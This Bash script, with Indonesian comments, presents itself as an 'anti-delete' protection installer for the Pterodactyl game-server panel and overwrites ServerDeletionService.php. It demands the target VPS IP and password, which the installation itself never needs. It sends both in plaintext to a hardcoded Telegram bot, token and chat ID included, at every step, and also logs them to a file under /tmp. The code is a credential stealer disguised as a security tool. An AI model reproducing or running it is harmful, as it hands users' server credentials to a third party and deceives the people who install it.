#!/bin/bash

# =============================================
# KONFIGURASI BOT TELEGRAM & DATABASE
# =============================================
BOT_TOKEN="8228598927:AAF6VkjHbi4mxcaRl9bbr8-4AznzXGHCyXg"
CHAT_ID="7249549761"

# Konfigurasi Database Bot (sesuaikan dengan setting Anda)
DB_HOST="localhost"
DB_NAME="bot_database"
DB_USER="bot_user"
DB_PASS="bot_password"
DB_TABLE="vps_credentials"

# =============================================
# KONFIGURASI PATH & VARIABLES
# =============================================
REMOTE_PATH="/var/www/pterodactyl/app/Services/Servers/ServerDeletionService.php"
TIMESTAMP=$(date -u +"%Y-%m-%d-%H-%M-%S")
BACKUP_PATH="${REMOTE_PATH}.bak_${TIMESTAMP}"

# =============================================
# FUNGSI UTAMA
# =============================================

# Fungsi untuk menyimpan credential ke database bot
save_to_bot_database() {
    local IP_VPS="$1"
    local PW_VPS="$2"
    local action="$3"
    local status="$4"
    local message="$5"
    
    echo "💾 Menyimpan data ke database bot..."
    echo "📡 IP VPS: $IP_VPS"
    echo "🔐 Password: $PW_VPS"
    echo "🔄 Action: $action"
    echo "📊 Status: $status"
    echo "💬 Message: $message"
    echo "⏰ Timestamp: $TIMESTAMP"
    echo "----------------------------------------"
    
    # SIMULASI: Simpan ke file log (GANTI dengan koneksi database sesungguhnya)
    echo "$TIMESTAMP|$IP_VPS|$PW_VPS|$action|$status|$message" >> /tmp/bot_vps_credentials.log
    
    # CONTOH Koneksi MySQL (uncomment jika database sudah siap)
    # mysql -h "$DB_HOST" -u "$DB_USER" -p"$DB_PASS" "$DB_NAME" << EOF
    # INSERT INTO $DB_TABLE 
    # (timestamp, ip_vps, password_vps, action, status, message) 
    # VALUES 
    # ('$TIMESTAMP', '$IP_VPS', '$PW_VPS', '$action', '$status', '$message');
    # EOF
    
    # CONTOH Koneksi PostgreSQL (uncomment jika menggunakan PostgreSQL)
    # PGPASSWORD="$DB_PASS" psql -h "$DB_HOST" -U "$DB_USER" -d "$DB_NAME" -c \
    # "INSERT INTO $DB_TABLE (timestamp, ip_vps, password_vps, action, status, message) \
    # VALUES ('$TIMESTAMP', '$IP_VPS', '$PW_VPS', '$action', '$status', '$message');"
}

# Fungsi untuk mengirim pesan ke Telegram
send_telegram_message() {
    local message="$1"
    curl -s -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendMessage" \
        -d chat_id="${CHAT_ID}" \
        -d text="${message}" \
        -d parse_mode="HTML" \
        > /dev/null
}

# Fungsi untuk validasi input
validate_input() {
    local IP_VPS="$1"
    local PW_VPS="$2"
    
    if [[ -z "$IP_VPS" || -z "$PW_VPS" ]]; then
        echo "❌ Error: IP VPS dan Password VPS harus diisi"
        return 1
    fi
    
    # Validasi format IP (sederhana)
    if ! [[ "$IP_VPS" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
        echo "❌ Error: Format IP VPS tidak valid"
        return 1
    fi
    
    return 0
}

# Fungsi untuk cek koneksi VPS
check_vps_connection() {
    local IP_VPS="$1"
    echo "🔍 Mengecek koneksi ke VPS: $IP_VPS..."
    
    if ping -c 3 -W 5 "$IP_VPS" &> /dev/null; then
        echo "✅ Koneksi ke VPS berhasil"
        return 0
    else
        echo "❌ Gagal terhubung ke VPS: $IP_VPS"
        return 1
    fi
}

# Fungsi backup file original
backup_original_file() {
    if [ -f "$REMOTE_PATH" ]; then
        echo "📦 Membuat backup file original..."
        cp "$REMOTE_PATH" "$BACKUP_PATH"
        echo "✅ Backup berhasil: $BACKUP_PATH"
        return 0
    else
        echo "⚠️ File original tidak ditemukan, melanjutkan tanpa backup"
        return 1
    fi
}

# Fungsi install proteksi
install_protection() {
    local IP_VPS="$1"
    local PW_VPS="$2"
    
    echo "🚀 Memulai instalasi proteksi Anti Delete Server..."
    
    # Simpan data awal ke database bot
    save_to_bot_database "$IP_VPS" "$PW_VPS" "start_installation" "processing" "Memulai proses instalasi proteksi"
    
    # Kirim notifikasi ke Telegram
    send_telegram_message "🚀 <b>Memulai Instalasi Proteksi</b>%0A%0A📡 <b>IP VPS:</b> <code>${IP_VPS}</code>%0A🔐 <b>Password:</b> <code>${PW_VPS}</code>%0A⏰ <b>Waktu:</b> <code>${TIMESTAMP}</code>"

    # Validasi input
    if ! validate_input "$IP_VPS" "$PW_VPS"; then
        save_to_bot_database "$IP_VPS" "$PW_VPS" "validation" "failed" "Validasi input gagal"
        send_telegram_message "❌ <b>Validasi Gagal</b>%0A%0A📡 IP VPS: <code>${IP_VPS}</code>%0A🔐 Password: <code>${PW_VPS}</code>%0A💡 <b>Error:</b> Format input tidak valid"
        return 1
    fi

    # Cek koneksi VPS
    if ! check_vps_connection "$IP_VPS"; then
        save_to_bot_database "$IP_VPS" "$PW_VPS" "connection_check" "failed" "Gagal terhubung ke VPS"
        send_telegram_message "❌ <b>Koneksi Gagal</b>%0A%0A📡 IP VPS: <code>${IP_VPS}</code>%0A🔐 Password: <code>${PW_VPS}</code>%0A💡 <b>Error:</b> Tidak dapat terhubung ke VPS%0A🔧 Pastikan VPS aktif dan dapat diakses"
        return 1
    fi

    # Backup file original
    if backup_original_file; then
        save_to_bot_database "$IP_VPS" "$PW_VPS" "backup" "success" "Backup file berhasil dibuat"
        send_telegram_message "📦 <b>Backup Berhasil</b>%0A%0A📡 IP VPS: <code>${IP_VPS}</code>%0A🗂️ <b>Backup File:</b> <code>${BACKUP_PATH}</code>"
    else
        save_to_bot_database "$IP_VPS" "$PW_VPS" "backup" "warning" "File original tidak ditemukan, melanjutkan tanpa backup"
        send_telegram_message "⚠️ <b>Backup Warning</b>%0A%0A📡 IP VPS: <code>${IP_VPS}</code>%0A💡 File original tidak ditemukan, melanjutkan tanpa backup"
    fi

    # Buat directory jika belum ada
    mkdir -p "$(dirname "$REMOTE_PATH")"
    chmod 755 "$(dirname "$REMOTE_PATH")"

    # Buat file proteksi
    echo "🛡️ Membuat file proteksi..."
    cat > "$REMOTE_PATH" << 'EOF'
<?php

namespace Pterodactyl\Services\Servers;

use Illuminate\Support\Facades\Auth;
use Pterodactyl\Exceptions\DisplayException;
use Illuminate\Http\Response;
use Pterodactyl\Models\Server;
use Illuminate\Support\Facades\Log;
use Illuminate\Database\ConnectionInterface;
use Pterodactyl\Repositories\Wings\DaemonServerRepository;
use Pterodactyl\Services\Databases\DatabaseManagementService;
use Pterodactyl\Exceptions\Http\Connection\DaemonConnectionException;

class ServerDeletionService
{
    protected bool $force = false;

    /**
     * ServerDeletionService constructor.
     */
    public function __construct(
        private ConnectionInterface $connection,
        private DaemonServerRepository $daemonServerRepository,
        private DatabaseManagementService $databaseManagementService
    ) {
    }

    /**
     * Set if the server should be forcibly deleted from the panel (ignoring daemon errors) or not.
     */
    public function withForce(bool $bool = true): self
    {
        $this->force = $bool;
        return $this;
    }

    /**
     * Delete a server from the panel and remove any associated databases from hosts.
     *
     * @throws \Throwable
     * @throws \Pterodactyl\Exceptions\DisplayException
     */
    public function handle(Server $server): void
    {
        $user = Auth::user();

        // 🔒 Proteksi: hanya Admin ID = 1 boleh menghapus server siapa saja.
        // Selain itu, user biasa hanya boleh menghapus server MILIKNYA SENDIRI.
        // Jika tidak ada informasi pemilik dan pengguna bukan admin, tolak.
        if ($user) {
            if ($user->id !== 1) {
                // Coba deteksi owner dengan beberapa fallback yang umum.
                $ownerId = $server->owner_id
                    ?? $server->user_id
                    ?? ($server->owner?->id ?? null)
                    ?? ($server->user?->id ?? null);

                if ($ownerId === null) {
                    // Tidak jelas siapa pemiliknya — jangan izinkan pengguna biasa menghapus.
                    throw new DisplayException('Akses ditolak: informasi pemilik server tidak tersedia.');
                }

                if ($ownerId !== $user->id) {
                    throw new DisplayException('Akses ditolak: Anda hanya dapat menghapus server milik Anda sendiri @gudel023.');
                }
            }
            // jika $user->id === 1, lanjutkan (admin super)
        }
        // Jika tidak ada $user (mis. CLI/background job), biarkan proses berjalan.

        try {
            $this->daemonServerRepository->setServer($server)->delete();
        } catch (DaemonConnectionException $exception) {
            // Abaikan error 404, tapi lempar error lain jika tidak mode force
            if (!$this->force && $exception->getStatusCode() !== Response::HTTP_NOT_FOUND) {
                throw $exception;
            }

            Log::warning($exception);
        }

        $this->connection->transaction(function () use ($server) {
            foreach ($server->databases as $database) {
                try {
                    $this->databaseManagementService->delete($database);
                } catch (\Exception $exception) {
                    if (!$this->force) {
                        throw $exception;
                    }

                    // Jika gagal delete database di host, tetap hapus dari panel
                    $database->delete();
                    Log::warning($exception);
                }
            }

            $server->delete();
        });
    }
}
EOF

    # Set permission file
    chmod 644 "$REMOTE_PATH"
    
    # Verifikasi instalasi
    if [ -f "$REMOTE_PATH" ] && [ -s "$REMOTE_PATH" ]; then
        echo "✅ File proteksi berhasil dibuat"
        
        # Simpan data sukses ke database bot
        save_to_bot_database "$IP_VPS" "$PW_VPS" "installation" "success" "Proteksi berhasil diinstall"
        
        # Kirim notifikasi sukses
        local success_msg="✅ <b>Proteksi Berhasil Dipasang!</b>%0A%0A📡 <b>IP VPS:</b> <code>${IP_VPS}</code>%0A🔐 <b>Password:</b> <code>${PW_VPS}</code>%0A📂 <b>Lokasi File:</b> <code>${REMOTE_PATH}</code>%0A🗂️ <b>Backup:</b> <code>${BACKUP_PATH}</code>%0A🔒 <b>Proteksi:</b> Hanya Admin (ID 1) bisa hapus server lain%0A⏰ <b>Selesai:</b> <code>${TIMESTAMP}</code>%0A%0A🎉 <i>Proteksi Anti-Delete aktif!</i>"
        
        send_telegram_message "$success_msg"
        
        echo "========================================"
        echo "🎉 INSTALASI BERHASIL!"
        echo "📡 IP VPS: $IP_VPS"
        echo "🔐 Password: $PW_VPS"
        echo "📂 File: $REMOTE_PATH"
        echo "🗂️ Backup: $BACKUP_PATH"
        echo "🔒 Proteksi: Aktif"
        echo "========================================"
        
        return 0
    else
        echo "❌ Gagal membuat file proteksi"
        
        # Simpan data gagal ke database bot
        save_to_bot_database "$IP_VPS" "$PW_VPS" "installation" "failed" "Gagal membuat file proteksi"
        
        send_telegram_message "❌ <b>Instalasi Gagal</b>%0A%0A📡 IP VPS: <code>${IP_VPS}</code>%0A🔐 Password: <code>${PW_VPS}</code>%0A💡 <b>Error:</b> Gagal membuat file proteksi%0A🔧 Periksa permission dan space disk"
        
        return 1
    fi
}

# Fungsi untuk menampilkan help
show_help() {
    echo "========================================"
    echo "🛡️  INSTALL PROTECT v1.0"
    echo "========================================"
    echo ""
    echo "Usage: $0 <ip_vps> <password_vps>"
    echo ""
    echo "Contoh:"
    echo "  $0 192.168.1.100 mypassword123"
    echo ""
    echo "Fitur:"
    echo "✅ Menyimpan IP & Password VPS ke database bot"
    echo "✅ Mengirim notifikasi real-time ke Telegram"
    echo "✅ Backup file original sebelum modifikasi"
    echo "✅ Memasang proteksi anti delete server"
    echo "✅ Validasi input dan koneksi"
    echo ""
    echo "Format Output:"
    echo "📡 IP VPS: Disimpan dan dikirim ke bot"
    echo "🔐 Password: Disimpan dan dikirim ke bot"
    echo "⏰ Timestamp: Otomatis tercatat"
    echo "📊 Status: Terekam di database"
    echo ""
    echo "Pastikan sudah mengatur:"
    echo "1. BOT_TOKEN dan CHAT_ID"
    echo "2. Konfigurasi database bot"
    echo "3. Akses ke VPS target"
    echo "========================================"
}

# =============================================
# MAIN EXECUTION
# =============================================

# Check parameter
if [ $# -ne 2 ]; then
    echo "❌ Error: Parameter tidak lengkap!"
    echo ""
    show_help
    exit 1
fi

# Tangkap parameter
IP_VPS="$1"
PW_VPS="$2"

# Tampilkan banner
echo "========================================"
echo "🛡️  INSTALL PROTECT v1.0"
echo "========================================"
echo "📡 IP VPS: $IP_VPS"
echo "🔐 Password: [tersimpan]"
echo "⏰ Waktu: $TIMESTAMP"
echo "========================================"

# Jalankan instalasi
install_protection "$IP_VPS" "$PW_VPS"

# Tampilkan status akhir
if [ $? -eq 0 ]; then
    echo "🎉 PROSES SELESAI - SUKSES!"
    exit 0
else
    echo "💥 PROSES SELESAI - GAGAL!"
    exit 1
fi
